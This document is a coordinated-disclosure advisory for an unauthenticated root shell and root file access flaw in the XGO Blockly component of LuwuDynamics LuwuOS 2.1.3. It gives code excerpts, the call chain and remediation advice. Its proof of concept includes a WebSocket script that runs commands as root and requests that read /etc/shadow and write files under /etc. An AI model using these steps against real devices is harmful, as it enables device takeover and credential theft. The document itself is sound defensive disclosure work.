# [CVE-TBD] LuwuDynamics XGO LuwuOS 2.1.3 Missing Authentication in XGO Blockly Exposes Root Shell and Root File Access

## VulDB Submission Fields

- Vendor: LuwuDynamics
- Product: LuwuOS
- Version or Commit: 2.1.3 (system image luwuos_0829_v_2.1.3.shrink.img, SHA-256 39e154f08d75bdec4c49e359f3d52456e25e9265df85e60c2ca7d71e40e328db), xgo-blockly-luwuos 1.0.6.10
- Vulnerability: Missing Authentication for Critical Function (CWE-306)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/luwudynamics-luwuos/01-xgo-blockly-missing-authentication
- Description:

```
A missing authentication for critical function vulnerability was discovered in LuwuDynamics XGO LuwuOS firmware v2.1.3. The XGO Blockly component (xgo-blockly-luwuos 1.0.6.10) exposes privileged services on TCP ports 8000 and 9010 without any authentication: the WebSocket endpoint on port 9010 starts an interactive bash PTY as root for every connection (services/ssh_terminal.py), and the HTTP API on port 8000 allows unauthenticated Python code execution (/api/run-code) as well as unrestricted root file read, write, delete, rename and directory listing (/api/files/*), all of which run as root. The optional application password lock (routes/encryption.py) is checked only in the browser front end, so the back end continues to serve these interfaces after a PIN has been configured. The services are active while graphical programming is in use on the device, and they can also be started remotely without credentials through POST /portal-api/coding/start, because the portal API is unauthenticated when no PIN is set. Reproduction: open ws://<host>:9010, send {"type":"input","data":"id\n"} and receive uid=0(root), or request GET /api/files/read?path=/etc/shadow to obtain the root password hash. This gives any host on the device network complete control of the robot host, and it bypasses the portal PIN and the Blockly lock. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The XGO Blockly programming environment ships with two network services that accept commands from any client without authentication: a Flask API on TCP port 8000 and a WebSocket terminal on TCP port 9010. The terminal allocates a PTY and runs `bash` as the service user, which is root; the API exposes code execution and a complete root filesystem manager. The application's own password lock is enforced only by the browser, so the backend remains fully accessible after the owner configures a lock.

### Affected Product and Firmware

- Vendor: LuwuDynamics
- Product: XGO LuwuOS (XGO robot dog and wheel-legged robot host system, Raspberry Pi CM4/CM5)
- Version: 2.1.3 (`luwuos_0829_v_2.1.3.shrink.img.gz`, build date 2026-08-29)
- Image SHA-256: `39e154f08d75bdec4c49e359f3d52456e25e9265df85e60c2ca7d71e40e328db`
- Component: `xgo-blockly-luwuos` 1.0.6.10, installed under `/usr/local/lib/python3.13/dist-packages/xgo_blockly/`
- Key files: `services/ssh_terminal.py` (SHA-256 `4018cc2ae3577ab2fcfb2ea11be4dc060a8f64cde3db3b6c0aa65fb2eb850dc2`), `routes/api.py` (SHA-256 `e4cf9739eccebfef6179eebeca6d3d7d1585ce6cf9395941ad4d7523d6c1c744`), `app.py` (SHA-256 `1ebfc155e5f384970f006d3c7ddcf01d090319691ca1275e01300e1ce91e1c06`)

### Vulnerability Details and Root Cause

`create_app()` unconditionally starts the terminal service:

```python
def create_app(config_name=None):
    ...
    from .services.ssh_terminal import run_terminal_server_in_thread
    run_terminal_server_in_thread()
    return app
```

The terminal handler accepts every WebSocket connection, extracts no credential, and spawns a PTY shell:

```python
WS_PORT = 9010

class TerminalSession:
    def start(self):
        master_fd, slave_fd = pty.openpty()
        self.process = subprocess.Popen(
            ['bash'],
            stdin=slave_fd, stdout=slave_fd, stderr=slave_fd,
            preexec_fn=os.setsid,
            env={**os.environ, 'TERM': 'xterm-256color'}
        )
        os.close(slave_fd)
        self.fd = master_fd

async def terminal_handler(websocket, path=None):
    with _sessions_lock:
        if len(_sessions) >= MAX_SESSIONS:
            ...
    session = TerminalSession()
    _sessions[session_id] = session
    session.start()
    ...
    async for message in websocket:
        msg = json.loads(message)
        if msg.get('type') == 'input':
            os.write(session.fd, msg['data'].encode('utf-8'))

async def start_terminal_server():
    server = await websockets.serve(terminal_handler, '0.0.0.0', WS_PORT)
```

There is no authentication token, no origin check, and no binding to loopback. Because the coding application and the terminal service run as root (the launcher starts it without dropping privileges), the shell is a root shell.

The HTTP API has the same defect. The file manager endpoints call the filesystem helpers directly with attacker-supplied absolute paths:

```python
@api_bp.route('/files/read', methods=['GET'])
def files_read():
    path = request.args.get('path', '')
    if not os.path.isfile(path):
        return jsonify({'error': '...'}), 404
    content = file_manager.read_file(path)
    return jsonify({'content': content})

@api_bp.route('/files/write', methods=['POST'])
def files_write():
    data = request.get_json()
    ...
    file_manager.write_file(data['path'], data['content'])
    return jsonify({'success': True})
```

`FileManager.write_file()` calls `open(path, "w")` after creating directories, and `delete()` calls `shutil.rmtree()` or `os.remove()` on any path, without restricting the target to the projects directory.

The same API exposes Python execution:

```python
@api_bp.route('/run-code', methods=['POST'])
def run_code():
    data = request.get_json()
    code = data.get('code', '')
    ...
```

`/api/run-code` passes the submitted source to the execution engine and streams the output; the process runs as root.

The application's password lock (`routes/encryption.py`) stores a salted SHA-256 hash in `/opt/luwu-os/.xgo-blockly/lock.json` and returns a random token from `/api/encryption/verify`. No other route imports or checks `_active_tokens`, so the lock only gates the browser UI. In the tested firmware the lock was enabled with a password, and both `/api/run-code` and the terminal on port 9010 still worked without sending a token.

### Vulnerable Component / Function / Call Chain

```
launcher (/opt/luwu-os/launcher/build/luwu_launcher)
  -> /opt/luwu-os/apps/coding/main.py
     -> xgo_blockly.cli -> xgo_blockly.app.create_app()
        -> services/ssh_terminal.run_terminal_server_in_thread()
           -> websockets.serve(terminal_handler, '0.0.0.0', 9010)
              -> TerminalSession.start() -> Popen(['bash'])      # root PTY
        -> routes/api.py
           -> /api/run-code        -> code execution              # root
           -> /api/files/list|read|write|mkdir|delete|rename|upload
                                   -> os.listdir/open/rmtree/rename # root filesystem
```

The service can be started remotely without credentials: `POST /portal-api/coding/start` on the portal API triggers the LCD launcher to start the coding application, which in turn starts both ports. When the application is already in use, the services are reachable immediately.

### Authentication Requirements and Attack Conditions

- No authentication is required for the terminal or the file API; a TCP connection to the device is sufficient.
- The XGO Blockly application must be running. This is the state during graphical programming, and it can also be reached with the unauthenticated portal request `POST /portal-api/coding/start`.
- Setting the application password lock or the portal PIN does not change the outcome (verified).
- The services listen on `0.0.0.0`, so any host that can route to the device is a valid client.

### Proof of Concept and Reproduction

Tested against the vendor image running in an isolated aarch64 emulation environment.

Step 1 — root shell over the WebSocket terminal (`poc.sh` automates this):

```
$ python3 - <<'EOF'
import asyncio, json, websockets
async def main():
    async with websockets.connect("ws://<host>:9010") as ws:
        await ws.send(json.dumps({"type":"input","data":"id; uname -a\n"}))
        print(await ws.recv())
asyncio.run(main())
EOF
{"type": "output", "data": "uid=0(root) gid=0(root) groups=0(root)\r\n..."}
```

The HTTP upgrade succeeds without any credential and the server immediately prints a shell prompt:

```
HTTP/1.1 101 Switching Protocols
Upgrade: websocket
Connection: Upgrade
Server: Python/3.13 websockets/16.0
```

Step 2 — unauthenticated root file read (raw request in `poc-request.txt`):

```
GET /api/files/read?path=/etc/shadow HTTP/1.1
Host: <host>
```

```
{"content":"root:$y$j9T$...:20599:0:99999:7:::\ndaemon:*:20564:0:99999:7:::\n..."}
```

Step 3 — unauthenticated root file write:

```
POST /api/files/write HTTP/1.1
Host: <host>
Content-Type: application/json

{"path":"/etc/proof.txt","content":"unauthenticated root write\n"}
```

Response: `{"success":true}`; the file is created with owner `root:root`.

Control test: the same requests against the Flask API with a random path outside the projects directory return the file contents or a success message instead of a path error, which confirms that the path is not constrained to the intended project directory.

### Observed Results and Evidence

- WebSocket handshake returned `101 Switching Protocols` with no authentication headers; the first server frame contained a root prompt.
- Commands sent over the socket executed as `uid=0(root)`; a proof file was created by the shell.
- `/api/files/read?path=/etc/shadow` returned the shipped root password hash.
- `/api/files/write` created a file under `/etc` owned by root; `/api/files/list?path=/root` returned the root home directory.
- After enabling the application lock (lock.json present, status `enabled: true`), `/api/run-code` still executed code without a token and returned `UID=0`.

### Security Impact

Any host that can reach the robot on the network obtains a root shell and unrestricted read/write/delete access to the root filesystem, without authentication and regardless of the application lock or portal PIN. This allows persistent compromise, credential and cloud API key theft, replacement of robot control code, and direct manipulation of the robot's actuators through the vendor libraries. The missing authorization also defeats the product's parental-control style lock feature.

### CWE and CVSS Vector

- CWE-306: Missing Authentication for Critical Function
- Related weaknesses: CWE-862 (Missing Authorization), CWE-22 (Path Traversal, in the file API paths), CWE-668 (Exposure of Resource to Wrong Sphere)
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H = 8.8

### Related CVEs / Novelty Analysis

No CVE or public advisory exists for LuwuOS, XGO Blockly, or the xgo-blockly package. NVD keyword searches for `Luwu`, `LuwuDynamics`, `LuwuOS`, `XGO`, `xgo-blockly`, and `xgorobot` returned no matching entries, and no GitHub Security Advisory covers this component. The backend-only-UI lock pattern is a distinct root cause from the update channel issue in LUWUOS-F1 and from the credential issue in LUWUOS-F3.

### Suggested Remediation

- Require authentication on every Blockly HTTP route and on the terminal WebSocket handshake, for example a per-device token issued after `/api/encryption/verify`, and validate it server-side with a constant-time comparison.
- Bind the terminal service to `127.0.0.1` and proxy it through the authenticated interface, or remove it from production images.
- Restrict `/api/files/*` operations to `/opt/luwu-os/xgoBlocklyProjects` with `os.path.realpath()` containment checks, and reject absolute paths and `..` segments.
- Apply the same authorization check to `/api/run-code` and the upgrade routes, and run the Blockly service under an unprivileged account.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (`CVE-TBD`). This directory is the public advisory.
